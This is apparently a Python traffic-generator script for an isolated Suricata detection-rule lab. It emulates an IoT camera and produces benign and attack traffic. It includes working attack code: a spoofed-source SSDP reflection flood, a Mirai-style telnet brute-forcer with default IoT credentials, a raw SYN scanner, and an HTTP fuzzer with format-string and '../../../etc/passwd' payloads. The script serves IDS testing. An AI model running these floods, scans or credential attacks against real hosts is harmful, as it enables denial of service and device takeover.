#!/usr/bin/env python3
"""Traffic generators for the Kitsune Suricata rule lab (lg-remote, isolated Docker network).

Run inside the kitlab-suricata:1 container. Every behaviour is re-implemented from the public
source of the attack tool (cited per function); nothing is derived from the Kitsune dataset.
Subcommands: telnetd, ssdpd, fuzz, fuzz-benign, ssdp-flood, ssdp-benign, mirai-brute,
telnet-benign, mirai-scan, http-benign.
"""
import random, socket, sys, threading, time

def telnetd(ports=(23, 2323)):
    """Minimal telnet login service (a camera's busybox telnetd look-alike).
    Accepts admin/admin123 (the benign operator); every other pair gets 'Login incorrect'."""
    IAC_DO_ECHO = b"\xff\xfd\x01\xff\xfd\x1f\xff\xfb\x01\xff\xfb\x03"
    def handle(c):
        try:
            c.settimeout(10)
            f = c.makefile("rb")
            c.sendall(IAC_DO_ECHO + b"\r\nIPCAM login: ")
            user = f.readline().strip(b"\r\n\x00")
            c.sendall(b"Password: ")
            pw = f.readline().strip(b"\r\n\x00")
            if (user, pw) != (b"admin", b"admin123"):
                c.sendall(b"\r\nLogin incorrect\r\nIPCAM login: ")
                # Mirai keeps typing into any prompt (scanner.c consume_any_prompt).
                for _ in range(5):
                    line = f.readline()
                    if not line: break
                    c.sendall(b"\r\nLogin incorrect\r\nIPCAM login: ")
                return
            c.sendall(b"\r\n\r\nBusyBox v1.19.4 built-in shell (ash)\r\n# ")
            while True:
                line = f.readline()
                if not line: break
                cmd = line.strip(b"\r\n\x00")
                if cmd == b"exit": break
                if cmd.startswith(b"/bin/busybox "):
                    c.sendall(cmd.split(b" ", 1)[1] + b": applet not found\r\n# ")
                elif cmd == b"uptime":
                    c.sendall(b" 10:01:02 up 3 days,  2:04,  load average: 0.10, 0.08, 0.02\r\n# ")
                elif cmd == b"ls":
                    c.sendall(b"bin  dev  etc  home  lib  mnt  proc  sys  tmp  usr  var\r\n# ")
                else:
                    c.sendall(b"# ")
        except Exception:
            pass
        finally:
            c.close()
    def serve(port):
        s = socket.socket(); s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        s.bind(("0.0.0.0", port)); s.listen(64)
        while True:
            c, _ = s.accept(); threading.Thread(target=handle, args=(c,), daemon=True).start()
    for p in ports[1:]:
        threading.Thread(target=serve, args=(p,), daemon=True).start()
    serve(ports[0])

def ssdpd():
    """UPnP device answering M-SEARCH with a typical 200 OK (UPnP Device Architecture 1.1, 1.3.3)."""
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM); s.bind(("0.0.0.0", 1900))
    me = socket.gethostbyname(socket.gethostname())
    resp = ("HTTP/1.1 200 OK\r\nCACHE-CONTROL: max-age=1800\r\nEXT:\r\nLOCATION: http://%s:49152/rootDesc.xml\r\n"
            "SERVER: Linux/2.6 UPnP/1.0 IPCam/1.0\r\nST: upnp:rootdevice\r\n"
            "USN: uuid:2b1c0a3e-5a1b-4b7c-9d3e-0011223344ff::upnp:rootdevice\r\n\r\n" % me).encode()
    while True:
        data, addr = s.recvfrom(2048)
        if data.startswith(b"M-SEARCH"):
            s.sendto(resp, addr)

def ssdp_flood(victim, reflectors, count):
    """Saddam SSDP mode (Saddam.py:69-70, 182-188): M-SEARCH ssdp:all to each reflector,
    IP source spoofed to the victim, random UDP source port per packet."""
    from scapy.all import IP, UDP, Raw, send
    payload = (b'M-SEARCH * HTTP/1.1\r\nHOST: 239.255.255.250:1900\r\n'
               b'MAN: "ssdp:discover"\r\nMX: 2\r\nST: ssdp:all\r\n\r\n')
    pkts = []
    refl = reflectors.split(",")
    for i in range(count):
        pkts.append(IP(src=victim, dst=refl[i % len(refl)]) / UDP(sport=random.randint(1, 65535), dport=1900) / Raw(payload))
    send(pkts, inter=0.002, verbose=0)

def ssdp_benign():
    """A control point (DVR) discovering devices: 3 multicast M-SEARCH (UPnP DA 1.1 sends a few,
    MX seconds apart) and one NOTIFY ssdp:alive from itself."""
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.setsockopt(socket.IPPROTO_IP, socket.IP_MULTICAST_TTL, 2)
    probe = socket.socket(socket.AF_INET, socket.SOCK_DGRAM); probe.connect((sys.argv[2], 1900))
    s.setsockopt(socket.IPPROTO_IP, socket.IP_MULTICAST_IF, socket.inet_aton(probe.getsockname()[0]))
    s.settimeout(1)
    msg = (b'M-SEARCH * HTTP/1.1\r\nHOST: 239.255.255.250:1900\r\nMAN: "ssdp:discover"\r\n'
           b'MX: 1\r\nST: urn:schemas-upnp-org:device:MediaServer:1\r\n\r\n')
    for target in ("239.255.255.250", sys.argv[2]):
        for _ in range(3):
            s.sendto(msg, (target, 1900))
            try: s.recvfrom(2048)
            except socket.timeout: pass
            time.sleep(0.5)

SFUZZ_LITERALS = [  # sfuzz-sample/basic.http and basic-fuzz-strings.list (Simple-Fuzzer)
    "AREALLYBADSTRING", "%n", "%#123456x", "%s", "%%s", "%20s", "%%20s", "%20x", "%%20x",
    "%n%n%n%n%n", "%p%p%p%p%p", "%x%x%x%x%x", "%d%d%d%d%d", "%s%s%s%s%s", "%s%p%x%d",
    "%.1024d", "%.2048d", "%.4096d", "%99999999999s", "%08x", "%%20d", "%%20n", "%%20x", "%%20s",
    "undefined", "null", "(null)", "-1", "0xffffffff", "NaN", "../../../etc/passwd", "../../../../etc",
    "./../../../etc",
]
SFUZZ_SEQUENCES = ["A", "%n", "%f", "%%n", "%s%s%s%s%s", "%x%x%x%x%x"]
SFUZZ_TEMPLATES = [  # basic.http test blocks (HTTP/1.0 and 1.1 variants)
    "GET /FUZZ HTTP/1.0\r\n\r\n", "GET / FUZZ/1.0\r\n\r\n", "GET / HTTP/FUZZ.0\r\n\r\n",
    "GET FUZZ HTTP/1.0\r\n\r\n", "HEAD /FUZZ HTTP/1.0\r\n\r\n", "POST /FUZZ HTTP/1.0\r\n\r\n",
    "GET /cgi-bin/hi3510/param.cgi?cmd=FUZZ HTTP/1.1\r\nHost: cam\r\n\r\n",
    "GET /cgi-bin/hi3510/ptzctrl.cgi?-step=FUZZ HTTP/1.1\r\nHost: cam\r\n\r\n",
]

def send_http(host, port, req, wait=0.02):
    try:
        c = socket.create_connection((host, port), timeout=3)
        c.sendall(req.encode("latin-1"))
        try: c.recv(4096)
        except Exception: pass
        c.close()
    except Exception:
        pass
    time.sleep(wait)

def fuzz(host, port=80):
    """SFuzz network mode: one TCP connection per test case, FUZZ replaced by every literal and
    by every sequence repeated to growing lengths (seqstep), short ones and long ones."""
    cases = []
    for t in SFUZZ_TEMPLATES:
        for lit in SFUZZ_LITERALS:
            cases.append(t.replace("FUZZ", lit))
        for seq in SFUZZ_SEQUENCES:
            for n in (2, 8, 40, 400):
                cases.append(t.replace("FUZZ", seq * n))
    for c in cases:
        send_http(host, int(port), c)

def http_benign(host, port=80, n=30):
    """DVR / operator browsing the camera's web UI and CGIs (normal requests, %20 escapes)."""
    paths = ["/", "/index.html", "/cgi-bin/hi3510/param.cgi?cmd=getserverinfo",
             "/cgi-bin/hi3510/param.cgi?cmd=getvideoattr&-chn=11",
             "/cgi-bin/hi3510/ptzctrl.cgi?-step=0&-act=left&-speed=45",
             "/snapshot.cgi?user=admin&name=Front%20Door%20Cam", "/search?q=front%20door%20%28night%29"]
    for i in range(int(n)):
        p = paths[i % len(paths)]
        send_http(host, int(port), "GET %s HTTP/1.1\r\nHost: %s\r\nUser-Agent: Mozilla/5.0\r\nAccept: */*\r\n\r\n" % (p, host), 0.2)

def mirai_brute(host, tries=12):
    """Mirai scanner.c brute-force state machine (lines 462-600): username, password, then
    'enable', 'system', 'shell', 'sh' and the '/bin/busybox MIRAI' query (table.c:42-45, values
    include the trailing NUL since table_retrieve_val returns the stored length), each followed by
    a separate "\r\n" send. One credential pair per TCP connection, ports 23 (and 2323)."""
    creds = [("root", "xc3511"), ("root", "vizxv"), ("root", "admin"), ("admin", "admin"),
             ("root", "888888"), ("root", "xmhdipc"), ("root", "default"), ("root", "juantech"),
             ("root", "123456"), ("root", "54321"), ("support", "support"), ("root", "")]
    for i in range(int(tries)):
        u, p = creds[i % len(creds)]
        port = 2323 if i % 10 == 9 else 23
        try:
            c = socket.create_connection((host, port), timeout=3)
            c.recv(1024)  # IACs + login prompt
            for part in (u.encode(), b"\r\n"): c.send(part)
            time.sleep(0.05); c.recv(1024)
            for part in (p.encode(), b"\r\n"): c.send(part)
            time.sleep(0.05)
            for word in (b"enable\x00", b"system\x00", b"shell\x00", b"sh\x00", b"/bin/busybox MIRAI\x00"):
                try: c.recv(1024)
                except Exception: pass
                c.send(word); c.send(b"\r\n"); time.sleep(0.05)
            try: c.recv(1024)
            except Exception: pass
            c.close()
        except Exception as e:
            print("brute err", e)
        time.sleep(0.1)

def telnet_benign(host):
    """An operator logs in over telnet and runs two commands."""
    c = socket.create_connection((host, 23), timeout=3)
    c.recv(1024); c.sendall(b"admin\r\n"); time.sleep(0.2); c.recv(1024)
    c.sendall(b"admin123\r\n"); time.sleep(0.2); c.recv(1024)
    for cmd in (b"uptime\r\n", b"ls\r\n", b"exit\r\n"):
        c.sendall(cmd); time.sleep(0.3)
        try: c.recv(1024)
        except Exception: pass
    c.close()

def syn_burst(host, port=80, n=80):
    """Benign look-alike for the SYN-flood rule: n kernel TCP connects (SYNs with options) in < 1 s."""
    def one():
        try:
            c = socket.create_connection((host, int(port)), timeout=2); c.close()
        except Exception:
            pass
    th = [threading.Thread(target=one) for _ in range(int(n))]
    for t in th: t.start()
    for t in th: t.join()

def mirai_scan(net_prefix, count):
    """Mirai scanner.c raw SYN scan (lines 111-121, 205-231): IPv4 + 20-byte TCP header (doff 5,
    no options), SYN only, random window, random source port, destination port 23 (2323 one time
    in ten), TCP sequence number = destination IPv4 address."""
    from scapy.all import IP, TCP, send
    pkts = []
    for i in range(int(count)):
        dst = "%s.%d" % (net_prefix, random.randint(2, 254))
        seq = int.from_bytes(socket.inet_aton(dst), "big")
        dport = 2323 if random.randint(0, 9) == 0 else 23
        pkts.append(IP(dst=dst, id=random.randint(0, 65535), ttl=64) /
                    TCP(sport=random.randint(1024, 65535), dport=dport, flags="S", seq=seq,
                        window=random.randint(0, 65535), options=[]))
    send(pkts, inter=0.005, verbose=0)

if __name__ == "__main__":
    cmd, args = sys.argv[1], sys.argv[2:]
    {"telnetd": lambda: telnetd(), "ssdpd": ssdpd,
     "ssdp-flood": lambda: ssdp_flood(args[0], args[1], int(args[2])),
     "ssdp-benign": ssdp_benign, "fuzz": lambda: fuzz(*args), "http-benign": lambda: http_benign(*args),
     "mirai-brute": lambda: mirai_brute(*args), "telnet-benign": lambda: telnet_benign(args[0]),
     "mirai-scan": lambda: mirai_scan(args[0], args[1]), "syn-burst": lambda: syn_burst(*args)}[cmd]()
